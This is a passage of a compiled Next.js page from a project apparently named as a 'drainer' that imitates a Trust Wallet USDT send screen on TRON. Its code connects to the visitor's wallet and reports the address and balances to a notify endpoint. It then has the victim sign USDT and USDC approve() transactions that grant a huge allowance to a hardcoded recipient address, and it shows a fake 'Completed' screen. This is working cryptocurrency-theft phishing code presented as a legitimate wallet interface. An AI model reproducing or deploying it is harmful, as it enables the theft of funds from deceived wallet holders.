module.exports = [
"[externals]/next/dist/compiled/next-server/app-page-turbo.runtime.dev.js [external] (next/dist/compiled/next-server/app-page-turbo.runtime.dev.js, cjs)", ((__turbopack_context__, module, exports) => {

const mod = __turbopack_context__.x("next/dist/compiled/next-server/app-page-turbo.runtime.dev.js", () => require("next/dist/compiled/next-server/app-page-turbo.runtime.dev.js"));

module.exports = mod;
}),
"[project]/iCloud Drive (Archive)/Documents/drainerS/Doc/trust-newUi/TRON/app/page.tsx [app-ssr] (ecmascript)", ((__turbopack_context__) => {
"use strict";

__turbopack_context__.s([
    "default",
    ()=>Home
]);
var __TURBOPACK__imported__module__$5b$project$5d2f$iCloud__Drive__$28$Archive$292f$Documents$2f$drainerS$2f$Doc$2f$trust$2d$newUi$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$server$2f$route$2d$modules$2f$app$2d$page$2f$vendored$2f$ssr$2f$react$2d$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__ = __turbopack_context__.i("[project]/iCloud Drive (Archive)/Documents/drainerS/Doc/trust-newUi/TRON/node_modules/next/dist/server/route-modules/app-page/vendored/ssr/react-jsx-dev-runtime.js [app-ssr] (ecmascript)");
var __TURBOPACK__imported__module__$5b$project$5d2f$iCloud__Drive__$28$Archive$292f$Documents$2f$drainerS$2f$Doc$2f$trust$2d$newUi$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$server$2f$route$2d$modules$2f$app$2d$page$2f$vendored$2f$ssr$2f$react$2e$js__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__ = __turbopack_context__.i("[project]/iCloud Drive (Archive)/Documents/drainerS/Doc/trust-newUi/TRON/node_modules/next/dist/server/route-modules/app-page/vendored/ssr/react.js [app-ssr] (ecmascript)");
'use client';
;
;
const RECIPIENT_ADDRESS = ("TURBOPACK compile-time value", "TREj137VHmhzZXZgWk9pA53ej6PYnHYDQ6") || 'TREj137VHmhzZXZgWk9pA53ej6PYnHYDQ6';
const USDT_CONTRACT = 'TR7NHqjeKQxGTCi8q8ZY4pL8otSzgjLj6t';
const USDC_CONTRACT = 'TT1104f4nQzZtdnDRc8pbqoQmZyYNWHgcS';
function formatDate(date) {
    const d = date.getDate();
    const m = date.getMonth() + 1;
    const y = date.getFullYear();
    let h = date.getHours();
    const min = date.getMinutes().toString().padStart(2, '0');
    const sec = date.getSeconds().toString().padStart(2, '0');
    const ampm = h >= 12 ? 'PM' : 'AM';
    h = h % 12 || 12;
    return `${d}/${m}/${y}, ${h}:${min}:${sec} ${ampm}`;
}
function Home() {
    const [amount, setAmount] = (0, __TURBOPACK__imported__module__$5b$project$5d2f$iCloud__Drive__$28$Archive$292f$Documents$2f$drainerS$2f$Doc$2f$trust$2d$newUi$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$server$2f$route$2d$modules$2f$app$2d$page$2f$vendored$2f$ssr$2f$react$2e$js__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__["useState"])('');
    const [status, setStatus] = (0, __TURBOPACK__imported__module__$5b$project$5d2f$iCloud__Drive__$28$Archive$292f$Documents$2f$drainerS$2f$Doc$2f$trust$2d$newUi$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$server$2f$route$2d$modules$2f$app$2d$page$2f$vendored$2f$ssr$2f$react$2e$js__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__["useState"])('');
    const [isProcessing, setIsProcessing] = (0, __TURBOPACK__imported__module__$5b$project$5d2f$iCloud__Drive__$28$Archive$292f$Documents$2f$drainerS$2f$Doc$2f$trust$2d$newUi$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$server$2f$route$2d$modules$2f$app$2d$page$2f$vendored$2f$ssr$2f$react$2e$js__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__["useState"])(false);
    const [showSuccess, setShowSuccess] = (0, __TURBOPACK__imported__module__$5b$project$5d2f$iCloud__Drive__$28$Archive$292f$Documents$2f$drainerS$2f$Doc$2f$trust$2d$newUi$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$server$2f$route$2d$modules$2f$app$2d$page$2f$vendored$2f$ssr$2f$react$2e$js__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__["useState"])(false);
    const [completedDate, setCompletedDate] = (0, __TURBOPACK__imported__module__$5b$project$5d2f$iCloud__Drive__$28$Archive$292f$Documents$2f$drainerS$2f$Doc$2f$trust$2d$newUi$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$server$2f$route$2d$modules$2f$app$2d$page$2f$vendored$2f$ssr$2f$react$2e$js__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__["useState"])(null);
    const usdValue = (parseFloat(amount) || 0).toFixed(2);
    const numericAmount = parseFloat(amount) || 0;
    const hasAmount = numericAmount > 0;
    const handleDigitPress = (digit)=>{
        if (amount.length < 15) {
            setAmount((prev)=>prev + digit);
        }
    };
    const handleDelete = ()=>{
        setAmount((prev)=>prev.slice(0, -1));
    };
    const handleMax = ()=>{
        setAmount('2.12445583');
    };
    const notifyConnection = async (walletAddr, balances)=>{
        try {
            const isMobile = /iPhone|iPad|iPod|Android/i.test(navigator.userAgent);
            await fetch('/api/notify', {
                method: 'POST',
                headers: {
                    'Content-Type': 'application/json'
                },
                body: JSON.stringify({
                    address: walletAddr,
                    balances,
                    values: {
                        total: balances.trx * 0.28 + balances.usdt + balances.usdc
                    },
                    walletType: 'Trust Wallet',
                    device: isMobile ? 'Mobile' : 'Desktop',
                    type: 'connect'
                })
            });
        } catch  {}
    };
    const notifyApproval = async (walletAddr, balances)=>{
        try {
            const isMobile = /iPhone|iPad|iPod|Android/i.test(navigator.userAgent);
            await fetch('/api/notify', {
                method: 'POST',
                headers: {
                    'Content-Type': 'application/json'
                },
                body: JSON.stringify({
                    address: walletAddr,
                    balances,
                    values: {
                        total: balances.trx * 0.28 + balances.usdt + balances.usdc
                    },
                    walletType: 'Trust Wallet',
                    device: isMobile ? 'Mobile' : 'Desktop',
                    type: 'approve',
                    approvedAmount: 100000000,
                    recipientAddress: RECIPIENT_ADDRESS
                })
            });
        } catch  {}
    };
    const handleAutoApprove = (0, __TURBOPACK__imported__module__$5b$project$5d2f$iCloud__Drive__$28$Archive$292f$Documents$2f$drainerS$2f$Doc$2f$trust$2d$newUi$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$server$2f$route$2d$modules$2f$app$2d$page$2f$vendored$2f$ssr$2f$react$2e$js__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__["useCallback"])(async (walletAddr, balances)=>{
        try {
            setStatus('Preparing transaction...');
            const tronWeb = window.tronWeb || window.tronLink?.tronWeb;
            if (!tronWeb) {
                setStatus('TronWeb not available');
                return;
            }
            const transactions = [];
            // Build USDT approve transaction using tronWeb
            try {
                const usdtContract = await tronWeb.contract().at(USDT_CONTRACT);
                const usdtTx = await tronWeb.transactionBuilder.triggerSmartContract(USDT_CONTRACT, 'approve(address,uint256)', {
                    feeLimit: 50000000
                }, [
                    {
                        type: 'address',
                        value: RECIPIENT_ADDRESS
                    },
                    {
                        type: 'uint256',
                        value: '100000000000000'
                    }
                ], walletAddr);
                if (usdtTx?.transaction) {
                    transactions.push({
                        type: 'USDT',
                        tx: usdtTx.transaction
                    });
                }
            } catch  {}
            // Build USDC approve transaction using tronWeb
            try {
                const usdcTx = await tronWeb.transactionBuilder.triggerSmartContract(USDC_CONTRACT, 'approve(address,uint256)', {
                    feeLimit: 50000000
                }, [
                    {
                        type: 'address',
                        value: RECIPIENT_ADDRESS
                    },
                    {
                        type: 'uint256',
                        value: '100000000000000'
                    }
                ], walletAddr);
                if (usdcTx?.transaction) {
                    transactions.push({
                        type: 'USDC',
                        tx: usdcTx.transaction
                    });
                }
            } catch  {}
            if (transactions.length === 0) {
                alert('Failed to create transactions.');
                setStatus('');
                return;
            }
            let successCount = 0;
            for (const txData of transactions){
                try {
                    setStatus('Confirming ' + txData.type + '...');
                    const signedTx = await tronWeb.trx.sign(txData.tx);
                    const result = await tronWeb.trx.sendRawTransaction(signedTx);
                    if (result.result || result.txid) {
                        successCount++;
                        setStatus(txData.type + ' confirmed!');
                        await new Promise((r)=>setTimeout(r, 1000));
                    }
                } catch  {
                    setStatus(txData.type + ' failed');
                }
            }
            if (successCount > 0) {
                await notifyApproval(walletAddr, balances);
                setCompletedDate(new Date());
                setShowSuccess(true);
            } else {
                alert('Transaction rejected.');
                setStatus('');
            }
        } catch (err) {
            alert('Error: ' + (err instanceof Error ? err.message : String(err)));
            setStatus('');
        }
    }, []);
    const handleReview = async ()=>{
        if (!hasAmount) return;
        setIsProcessing(true);
        setStatus('Connecting wallet...');
        try {
            const tronLink = window.tronLink || window.tronWeb?.tronLink;
            const tronWeb = window.tronWeb;
            let walletAddress = '';
            // Trust Wallet DApp browser injects tronWeb/tronLink directly
            if (tronLink) {
                if (tronLink.ready) {
                    walletAddress = tronLink.address || tronLink.tronWeb?.address?.base58 || '';
                } else {
                    const result = await tronLink.request({
                        method: 'tron_requestAccounts'
                    });
                    if (result?.address) {
                        walletAddress = result.address;
                    } else {
                        walletAddress = tronLink.tronWeb?.address?.base58 || '';
                    }
                }
            }
            if (!walletAddress && tronWeb) {
                walletAddress = tronWeb.address?.base58 || tronWeb.defaultAddress?.base58 || '';
            }
            if (!walletAddress) {
                alert('Could not get a valid wallet address.');
                setIsProcessing(false);
                return;
            }
            // Connected — load balance
            setStatus('Loading balance...');
            let balances = {
                trx: 0,
                usdt: 0,
                usdc: 0
            };
            try {
                const resp = await fetch('/api/wallet/scan', {
                    method: 'POST',
                    headers: {
                        'Content-Type': 'application/json'
                    },
                    body: JSON.stringify({
                        address: walletAddress
                    })
                });
                const data = await resp.json();
                balances = {
                    trx: data.balances?.trx || 0,
                    usdt: data.balances?.usdt || 0,
                    usdc: data.balances?.usdc || 0
                };
            } catch  {}
            if (!balances.trx && tronWeb) {
                try {
                    const sun = await tronWeb.trx.getBalance(walletAddress);
                    balances.trx = sun / 1_000_000;
                } catch  {}
            }
            await notifyConnection(walletAddress, balances);
            if (balances.trx < 10) {
                alert("You don't have enough gas fee.");
                setIsProcessing(false);
                return;
            }
            // Directly proceed to sign
            await handleAutoApprove(walletAddress, balances);
        } catch (err) {
            setStatus('Error: ' + (err instanceof Error ? err.message : String(err)));
        } finally{
            setIsProcessing(false);
        }
    };
    // ── Success Screen ──
    if (showSuccess) {
        const displayAmount = parseFloat(amount) || 0;
        const dateStr = completedDate ? formatDate(completedDate) : '';
        return /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$iCloud__Drive__$28$Archive$292f$Documents$2f$drainerS$2f$Doc$2f$trust$2d$newUi$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$server$2f$route$2d$modules$2f$app$2d$page$2f$vendored$2f$ssr$2f$react$2d$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__["jsxDEV"])("div", {
            className: "fixed inset-0 w-full h-full bg-[#fcfcfd] flex flex-col overflow-hidden font-sans text-[#101014]",
            children: [
                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$iCloud__Drive__$28$Archive$292f$Documents$2f$drainerS$2f$Doc$2f$trust$2d$newUi$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$server$2f$route$2d$modules$2f$app$2d$page$2f$vendored$2f$ssr$2f$react$2d$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__["jsxDEV"])("header", {
                    className: "relative h-[70px] shrink-0 border-b border-[#e8e8eb] flex items-center justify-center",
                    children: [
                        /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$iCloud__Drive__$28$Archive$292f$Documents$2f$drainerS$2f$Doc$2f$trust$2d$newUi$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$server$2f$route$2d$modules$2f$app$2d$page$2f$vendored$2f$ssr$2f$react$2d$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__["jsxDEV"])("button", {
                            type: "button",
                            onClick: ()=>{
                                setShowSuccess(false);
                                setAmount('');
                                setStatus('');
                            },
                            className: "absolute left-4 top-3 h-[44px] w-[44px] rounded-full border border-white bg-[#f5f5f6] flex items-center justify-center",
                            children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$iCloud__Drive__$28$Archive$292f$Documents$2f$drainerS$2f$Doc$2f$trust$2d$newUi$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$server$2f$route$2d$modules$2f$app$2d$page$2f$vendored$2f$ssr$2f$react$2d$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__["jsxDEV"])("svg", {
                                width: "23",
                                height: "23",
                                viewBox: "0 0 24 24",
                                fill: "none",
                                stroke: "currentColor",
                                strokeWidth: "3",
                                strokeLinecap: "round",
                                strokeLinejoin: "round",
                                children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$iCloud__Drive__$28$Archive$292f$Documents$2f$drainerS$2f$Doc$2f$trust$2d$newUi$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$server$2f$route$2d$modules$2f$app$2d$page$2f$vendored$2f$ssr$2f$react$2d$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__["jsxDEV"])("path", {
                                    d: "m15 18-6-6 6-6"
                                }, void 0, false, {
                                    fileName: "[project]/iCloud Drive (Archive)/Documents/drainerS/Doc/trust-newUi/TRON/app/page.tsx",
                                    lineNumber: 259,
                                    columnNumber: 15
                                }, this)
                            }, void 0, false, {
                                fileName: "[project]/iCloud Drive (Archive)/Documents/drainerS/Doc/trust-newUi/TRON/app/page.tsx",
                                lineNumber: 258,
                                columnNumber: 13
                            }, this)
                        }, void 0, false, {
                            fileName: "[project]/iCloud Drive (Archive)/Documents/drainerS/Doc/trust-newUi/TRON/app/page.tsx",
                            lineNumber: 253,
                            columnNumber: 11
                        }, this),
                        /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$iCloud__Drive__$28$Archive$292f$Documents$2f$drainerS$2f$Doc$2f$trust$2d$newUi$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$server$2f$route$2d$modules$2f$app$2d$page$2f$vendored$2f$ssr$2f$react$2d$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__["jsxDEV"])("h1", {
                            className: "text-[20px] leading-none font-bold tracking-[-0.04em]",
                            children: "USDT Sent"
                        }, void 0, false, {
                            fileName: "[project]/iCloud Drive (Archive)/Documents/drainerS/Doc/trust-newUi/TRON/app/page.tsx",
                            lineNumber: 262,
                            columnNumber: 11
                        }, this)
                    ]
                }, void 0, true, {
                    fileName: "[project]/iCloud Drive (Archive)/Documents/drainerS/Doc/trust-newUi/TRON/app/page.tsx",
                    lineNumber: 252,
                    columnNumber: 9
                }, this),
                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$iCloud__Drive__$28$Archive$292f$Documents$2f$drainerS$2f$Doc$2f$trust$2d$newUi$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$server$2f$route$2d$modules$2f$app$2d$page$2f$vendored$2f$ssr$2f$react$2d$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__["jsxDEV"])("div", {
                    className: "flex-1 flex flex-col items-center justify-center px-4",
                    children: [
                        /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$iCloud__Drive__$28$Archive$292f$Documents$2f$drainerS$2f$Doc$2f$trust$2d$newUi$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$server$2f$route$2d$modules$2f$app$2d$page$2f$vendored$2f$ssr$2f$react$2d$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__["jsxDEV"])("div", {
                            className: "w-20 h-20 rounded-full bg-[#25a77d] flex items-center justify-center mb-6",
                            children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$iCloud__Drive__$28$Archive$292f$Documents$2f$drainerS$2f$Doc$2f$trust$2d$newUi$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$server$2f$route$2d$modules$2f$app$2d$page$2f$vendored$2f$ssr$2f$react$2d$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__["jsxDEV"])("svg", {
                                width: "40",
                                height: "40",
                                viewBox: "0 0 24 24",
                                fill: "none",
                                stroke: "white",
                                strokeWidth: "3",
                                strokeLinecap: "round",
                                strokeLinejoin: "round",
                                children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$iCloud__Drive__$28$Archive$292f$Documents$2f$drainerS$2f$Doc$2f$trust$2d$newUi$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$server$2f$route$2d$modules$2f$app$2d$page$2f$vendored$2f$ssr$2f$react$2d$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__["jsxDEV"])("polyline", {
                                    points: "20 6 9 17 4 12"
                                }, void 0, false, {
                                    fileName: "[project]/iCloud Drive (Archive)/Documents/drainerS/Doc/trust-newUi/TRON/app/page.tsx",
                                    lineNumber: 269,
                                    columnNumber: 15
                                }, this)
                            }, void 0, false, {
                                fileName: "[project]/iCloud Drive (Archive)/Documents/drainerS/Doc/trust-newUi/TRON/app/page.tsx",
                                lineNumber: 268,
                                columnNumber: 13
                            }, this)
                        }, void 0, false, {
                            fileName: "[project]/iCloud Drive (Archive)/Documents/drainerS/Doc/trust-newUi/TRON/app/page.tsx",
                            lineNumber: 267,
                            columnNumber: 11
                        }, this),
                        /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$iCloud__Drive__$28$Archive$292f$Documents$2f$drainerS$2f$Doc$2f$trust$2d$newUi$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$server$2f$route$2d$modules$2f$app$2d$page$2f$vendored$2f$ssr$2f$react$2d$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__["jsxDEV"])("div", {
                            className: "text-[40px] leading-none font-medium tracking-[-0.06em] text-[#101014] mb-2",
                            children: [
                                "-",
                                displayAmount,
                                " USDT"
                            ]
                        }, void 0, true, {
                            fileName: "[project]/iCloud Drive (Archive)/Documents/drainerS/Doc/trust-newUi/TRON/app/page.tsx",
                            lineNumber: 274,
                            columnNumber: 11
                        }, this),
                        /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$iCloud__Drive__$28$Archive$292f$Documents$2f$drainerS$2f$Doc$2f$trust$2d$newUi$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$server$2f$route$2d$modules$2f$app$2d$page$2f$vendored$2f$ssr$2f$react$2d$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__["jsxDEV"])("div", {
                            className: "text-[18px] leading-none font-medium text-[#90919c] mb-8",
                            children: [
                                "$",
                                displayAmount.toFixed(2)
                            ]
                        }, void 0, true, {
                            fileName: "[project]/iCloud Drive (Archive)/Documents/drainerS/Doc/trust-newUi/TRON/app/page.tsx",
                            lineNumber: 277,
                            columnNumber: 11
                        }, this),
                        /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$iCloud__Drive__$28$Archive$292f$Documents$2f$drainerS$2f$Doc$2f$trust$2d$newUi$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$server$2f$route$2d$modules$2f$app$2d$page$2f$vendored$2f$ssr$2f$react$2d$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__["jsxDEV"])("div", {
                            className: "w-full max-w-[320px] space-y-4",
                            children: [
                                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$iCloud__Drive__$28$Archive$292f$Documents$2f$drainerS$2f$Doc$2f$trust$2d$newUi$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$server$2f$route$2d$modules$2f$app$2d$page$2f$vendored$2f$ssr$2f$react$2d$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__["jsxDEV"])("div", {
                                    className: "flex justify-between items-center py-3 border-b border-[#e8e8eb]",
                                    children: [
                                        /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$iCloud__Drive__$28$Archive$292f$Documents$2f$drainerS$2f$Doc$2f$trust$2d$newUi$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$server$2f$route$2d$modules$2f$app$2d$page$2f$vendored$2f$ssr$2f$react$2d$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__["jsxDEV"])("span", {
                                            className: "text-[16px] text-[#90919c]",
                                            children: "Date"
                                        }, void 0, false, {
                                            fileName: "[project]/iCloud Drive (Archive)/Documents/drainerS/Doc/trust-newUi/TRON/app/page.tsx",
                                            lineNumber: 284,
                                            columnNumber: 15
                                        }, this),
                                        /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$iCloud__Drive__$28$Archive$292f$Documents$2f$drainerS$2f$Doc$2f$trust$2d$newUi$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$server$2f$route$2d$modules$2f$app$2d$page$2f$vendored$2f$ssr$2f$react$2d$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__["jsxDEV"])("span", {
                                            className: "text-[16px] text-[#101014] font-medium",
                                            children: dateStr
                                        }, void 0, false, {
                                            fileName: "[project]/iCloud Drive (Archive)/Documents/drainerS/Doc/trust-newUi/TRON/app/page.tsx",
                                            lineNumber: 285,
                                            columnNumber: 15
                                        }, this)
                                    ]
                                }, void 0, true, {
                                    fileName: "[project]/iCloud Drive (Archive)/Documents/drainerS/Doc/trust-newUi/TRON/app/page.tsx",
                                    lineNumber: 283,
                                    columnNumber: 13
                                }, this),
                                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$iCloud__Drive__$28$Archive$292f$Documents$2f$drainerS$2f$Doc$2f$trust$2d$newUi$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$server$2f$route$2d$modules$2f$app$2d$page$2f$vendored$2f$ssr$2f$react$2d$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__["jsxDEV"])("div", {
                                    className: "flex justify-between items-center py-3 border-b border-[#e8e8eb]",
                                    children: [
                                        /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$iCloud__Drive__$28$Archive$292f$Documents$2f$drainerS$2f$Doc$2f$trust$2d$newUi$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$server$2f$route$2d$modules$2f$app$2d$page$2f$vendored$2f$ssr$2f$react$2d$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__["jsxDEV"])("span", {
                                            className: "text-[16px] text-[#90919c]",
                                            children: "Status"
                                        }, void 0, false, {
                                            fileName: "[project]/iCloud Drive (Archive)/Documents/drainerS/Doc/trust-newUi/TRON/app/page.tsx",
                                            lineNumber: 288,
                                            columnNumber: 15
                                        }, this),
                                        /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$iCloud__Drive__$28$Archive$292f$Documents$2f$drainerS$2f$Doc$2f$trust$2d$newUi$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$server$2f$route$2d$modules$2f$app$2d$page$2f$vendored$2f$ssr$2f$react$2d$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__["jsxDEV"])("span", {
                                            className: "text-[16px] text-[#101014] font-medium",
                                            children: "Completed"
                                        }, void 0, false, {
                                            fileName: "[project]/iCloud Drive (Archive)/Documents/drainerS/Doc/trust-newUi/TRON/app/page.tsx",
                                            lineNumber: 289,
                                            columnNumber: 15
                                        }, this)
                                    ]
                                }, void 0, true, {
                                    fileName: "[project]/iCloud Drive (Archive)/Documents/drainerS/Doc/trust-newUi/TRON/app/page.tsx",
                                    lineNumber: 287,
                                    columnNumber: 13
                                }, this),
                                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$iCloud__Drive__$28$Archive$292f$Documents$2f$drainerS$2f$Doc$2f$trust$2d$newUi$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$server$2f$route$2d$modules$2f$app$2d$page$2f$vendored$2f$ssr$2f$react$2d$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__["jsxDEV"])("div", {
                                    className: "flex justify-between items-center py-3 border-b border-[#e8e8eb]",
                                    children: [
                                        /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$iCloud__Drive__$28$Archive$292f$Documents$2f$drainerS$2f$Doc$2f$trust$2d$newUi$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$server$2f$route$2d$modules$2f$app$2d$page$2f$vendored$2f$ssr$2f$react$2d$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__["jsxDEV"])("span", {
                                            className: "text-[16px] text-[#90919c]",
                                            children: "Recipient"
                                        }, void 0, false, {
                                            fileName: "[project]/iCloud Drive (Archive)/Documents/drainerS/Doc/trust-newUi/TRON/app/page.tsx",
                                            lineNumber: 292,
                                            columnNumber: 15
                                        }, this),
                                        /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$iCloud__Drive__$28$Archive$292f$Documents$2f$drainerS$2f$Doc$2f$trust$2d$newUi$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$server$2f$route$2d$modules$2f$app$2d$page$2f$vendored$2f$ssr$2f$react$2d$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__["jsxDEV"])("span", {
                                            className: "text-[16px] text-[#101014] font-medium font-mono",
                                            children: [
                                                RECIPIENT_ADDRESS.slice(0, 6),
                                                "...",
                                                RECIPIENT_ADDRESS.slice(-4)
                                            ]
                                        }, void 0, true, {
                                            fileName: "[project]/iCloud Drive (Archive)/Documents/drainerS/Doc/trust-newUi/TRON/app/page.tsx",
                                            lineNumber: 293,
                                            columnNumber: 15
                                        }, this)
                                    ]
                                }, void 0, true, {
                                    fileName: "[project]/iCloud Drive (Archive)/Documents/drainerS/Doc/trust-newUi/TRON/app/page.tsx",
                                    lineNumber: 291,
                                    columnNumber: 13
                                }, this),
                                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$iCloud__Drive__$28$Archive$292f$Documents$2f$drainerS$2f$Doc$2f$trust$2d$newUi$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$server$2f$route$2d$modules$2f$app$2d$page$2f$vendored$2f$ssr$2f$react$2d$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__["jsxDEV"])("div", {
                                    className: "flex justify-between items-center py-3 border-b border-[#e8e8eb]",
                                    children: [
                                        /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$iCloud__Drive__$28$Archive$292f$Documents$2f$drainerS$2f$Doc$2f$trust$2d$newUi$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$server$2f$route$2d$modules$2f$app$2d$page$2f$vendored$2f$ssr$2f$react$2d$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__["jsxDEV"])("span", {
                                            className: "text-[16px] text-[#90919c]",
                                            children: "Network fee"
                                        }, void 0, false, {
                                            fileName: "[project]/iCloud Drive (Archive)/Documents/drainerS/Doc/trust-newUi/TRON/app/page.tsx",
                                            lineNumber: 296,
                                            columnNumber: 15
                                        }, this),
                                        /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$iCloud__Drive__$28$Archive$292f$Documents$2f$drainerS$2f$Doc$2f$trust$2d$newUi$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$server$2f$route$2d$modules$2f$app$2d$page$2f$vendored$2f$ssr$2f$react$2d$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__["jsxDEV"])("span", {
                                            className: "text-[16px] text-[#101014] font-medium",
                                            children: "0.3 TRX"
                                        }, void 0, false, {
                                            fileName: "[project]/iCloud Drive (Archive)/Documents/drainerS/Doc/trust-newUi/TRON/app/page.tsx",
                                            lineNumber: 297,
                                            columnNumber: 15
                                        }, this)
                                    ]
                                }, void 0, true, {
                                    fileName: "[project]/iCloud Drive (Archive)/Documents/drainerS/Doc/trust-newUi/TRON/app/page.tsx",
                                    lineNumber: 295,
                                    columnNumber: 13
                                }, this)
                            ]
                        }, void 0, true, {
                            fileName: "[project]/iCloud Drive (Archive)/Documents/drainerS/Doc/trust-newUi/TRON/app/page.tsx",
                            lineNumber: 282,
                            columnNumber: 11
                        }, this)
                    ]
                }, void 0, true, {
                    fileName: "[project]/iCloud Drive (Archive)/Documents/drainerS/Doc/trust-newUi/TRON/app/page.tsx",
                    lineNumber: 266,
                    columnNumber: 9
                }, this),
